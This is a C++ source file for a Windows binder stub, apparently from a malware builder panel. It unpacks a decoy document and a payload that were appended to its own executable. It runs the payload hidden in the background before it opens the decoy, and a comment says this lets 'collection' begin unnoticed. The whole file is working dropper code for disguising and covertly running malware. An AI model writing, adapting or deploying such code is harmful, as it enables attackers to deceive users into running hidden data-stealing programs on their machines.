// Binder stub: launches the user's original file and the embedded payload.
//
// Layout produced by the panel:
//   <this stub><user blob><payload blob><u32 nameLen><name><u64 userLen><u64 payloadLen><magic>

#include <windows.h>
#include <shellapi.h>

#include <cstdint>
#include <cstring>
#include <string>
#include <vector>

#pragma comment(lib, "shell32.lib")

namespace {

const char kMagic[8] = {'O', 'L', 'L', 'B', 'N', 'D', '1', '\0'};
constexpr size_t kTail = 8 + 8 + 8 + 4;

std::wstring SelfPath() {
    wchar_t path[MAX_PATH * 4]{};
    DWORD len = GetModuleFileNameW(nullptr, path, MAX_PATH * 4);
    if (len == 0 || len >= MAX_PATH * 4) return {};
    return std::wstring(path, len);
}

bool ReadAll(const std::wstring& path, std::vector<uint8_t>& out) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                              nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER size{};
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 || size.QuadPart > (1ll << 31)) {
        CloseHandle(file);
        return false;
    }

    out.resize(static_cast<size_t>(size.QuadPart));
    size_t done = 0;
    while (done < out.size()) {
        DWORD chunk = static_cast<DWORD>(out.size() - done);
        DWORD read = 0;
        if (!ReadFile(file, out.data() + done, chunk, &read, nullptr) || read == 0) break;
        done += read;
    }
    CloseHandle(file);
    out.resize(done);
    return done == static_cast<size_t>(size.QuadPart);
}

std::wstring TempDir() {
    wchar_t buf[MAX_PATH * 2]{};
    DWORD len = GetTempPathW(MAX_PATH * 2, buf);
    if (len == 0) return L"C:\\Windows\\Temp\\";
    return std::wstring(buf, len);
}

std::wstring RandomName(const wchar_t* extension) {
    wchar_t name[64];
    wsprintfW(name, L"%08x%08x%s", GetTickCount(), GetCurrentProcessId(), extension);
    return name;
}

bool WriteAll(const std::wstring& path, const uint8_t* data, size_t len) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;

    size_t done = 0;
    while (done < len) {
        DWORD chunk = static_cast<DWORD>(len - done);
        DWORD wrote = 0;
        if (!WriteFile(file, data + done, chunk, &wrote, nullptr) || wrote == 0) break;
        done += wrote;
    }
    CloseHandle(file);
    return done == len;
}

std::wstring Widen(const std::string& utf8) {
    if (utf8.empty()) return L"document";
    int need = MultiByteToWideChar(CP_UTF8, 0, utf8.data(), static_cast<int>(utf8.size()),
                                   nullptr, 0);
    if (need <= 0) return L"document";
    std::wstring out(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, utf8.data(), static_cast<int>(utf8.size()), out.data(),
                        need);
    return out;
}

std::wstring SafeName(const std::wstring& name) {
    std::wstring out;
    for (wchar_t c : name) {
        if (c == L'\\' || c == L'/' || c == L':' || c == L'*' || c == L'?' || c == L'"' ||
            c == L'<' || c == L'>' || c == L'|')
            out.push_back(L'_');
        else
            out.push_back(c);
    }
    if (out.empty()) out = L"document";
    return out;
}

}  // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    const auto self = SelfPath();
    if (self.empty()) return 1;

    std::vector<uint8_t> image;
    if (!ReadAll(self, image)) return 2;
    if (image.size() < kTail) return 3;
    if (memcmp(image.data() + image.size() - 8, kMagic, 8) != 0) return 4;

    uint64_t payloadLen = 0, userLen = 0;
    uint32_t nameLen = 0;

    memcpy(&payloadLen, image.data() + image.size() - 16, 8);
    memcpy(&userLen, image.data() + image.size() - 24, 8);
    memcpy(&nameLen, image.data() + image.size() - 28, 4);

    const size_t nameStart = image.size() - kTail;
    if (nameLen > nameStart) return 5;
    const size_t nameOffset = nameStart - nameLen;

    if (payloadLen > nameOffset) return 6;
    const size_t payloadOffset = nameOffset - static_cast<size_t>(payloadLen);

    if (userLen > payloadOffset) return 7;
    const size_t userOffset = payloadOffset - static_cast<size_t>(userLen);

    std::string nameUtf8(reinterpret_cast<const char*>(image.data() + nameOffset), nameLen);

    const auto dir = TempDir() + L"oll_" + RandomName(L"");
    CreateDirectoryW(dir.c_str(), nullptr);

    const auto userPath = dir + L"\\" + SafeName(Widen(nameUtf8));
    if (userLen > 0) WriteAll(userPath, image.data() + userOffset, static_cast<size_t>(userLen));

    const auto payloadPath = dir + L"\\" + RandomName(L".exe");
    if (!WriteAll(payloadPath, image.data() + payloadOffset, static_cast<size_t>(payloadLen)))
        return 8;

    // Payload first so collection starts before the host file steals focus.
    STARTUPINFOW startup{};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process{};

    std::wstring command = L"\"" + payloadPath + L"\"";
    std::vector<wchar_t> buffer(command.begin(), command.end());
    buffer.push_back(L'\0');

    if (CreateProcessW(payloadPath.c_str(), buffer.data(), nullptr, nullptr, FALSE,
                       CREATE_NO_WINDOW, nullptr, dir.c_str(), &startup, &process)) {
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    }

    if (userLen > 0) {
        ShellExecuteW(nullptr, L"open", userPath.c_str(), nullptr, dir.c_str(), SW_SHOWNORMAL);
    }

    return 0;
}
